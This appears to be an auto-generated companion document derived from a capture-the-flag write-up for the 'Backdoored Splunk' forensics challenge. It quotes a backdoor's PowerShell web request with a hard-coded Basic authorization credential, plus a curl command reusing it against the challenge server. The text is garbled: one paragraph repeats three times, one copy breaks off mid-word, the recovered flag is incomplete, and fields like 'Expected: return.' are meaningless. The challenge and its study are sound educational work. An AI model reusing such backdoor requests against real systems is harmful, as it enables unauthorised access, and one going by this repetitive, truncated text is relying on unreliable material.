# Backdoored Splunk (forensics, 637 solves, 50 points)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF4FED0E83236153`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: temp/forensics_backdoored_splunk/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/forensics_backdoored_splunk/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

You are given a file and a url. When you go to the website you get an error. Googling the error you find that we can use curl to fix the error and access the site. reqbin. First we have to grep the splink files to find the info we need. Grepping authorization you found $OS = @($html = (Invoke-WebRequest http://chal.ctf.games:$32613 -Headers @{Authorization=("Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==")} -UseBasicParsing).Content Use this info to curl the website. curl http://chal.ctf.games:32613 -H "Authorization: Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==" You receive ZWNobyBmbGFnezYwYmIz

## Concept

You are given a file and a url. When you go to the website you get an error. Googling the error you find that we can use curl to fix the error and access the site. reqbin. First we have to grep the splink files to find the info we need. Grepping authorization you found $OS = @($html = (Invoke-WebRequest http://chal.ctf.games:$32613 -Headers @{Authorization=("Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==")} -UseBasicParsing).Content Use this info to curl the website. curl http://chal.ctf.games:32613 -H "Authorization: Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==" You receive ZWNobyBmbGFnezYwYmIz

## Objective

Reproduce the documented solution for Backdoored Splunk (forensics, 637 solves, 50 points) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

curl, file

## Phases

### exploitation: Solution

You are given a file and a url. When you go to the website you get an error. Googling the error you find that we can use curl to fix the error and access the site. reqbin. First we have to grep the splink files to find the info we need. Grepping authorization you found $OS = @($html = (Invoke-WebRequest http://chal.ctf.games:$32613 -Headers @{Authorization=("Basic YmFja2Rvb3I6dXNlX3RoaXNfdG9fYXV0aGVudGljYXRlX3dpdGhfdGhlX2RlcGxveWVkX2h0dHBfc2VydmVyCg==")} -UseBasicParsing).Content Use this info t

**Expected:** return.

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `temp/forensics_backdoored_splunk/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/forensics_backdoored_splunk/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
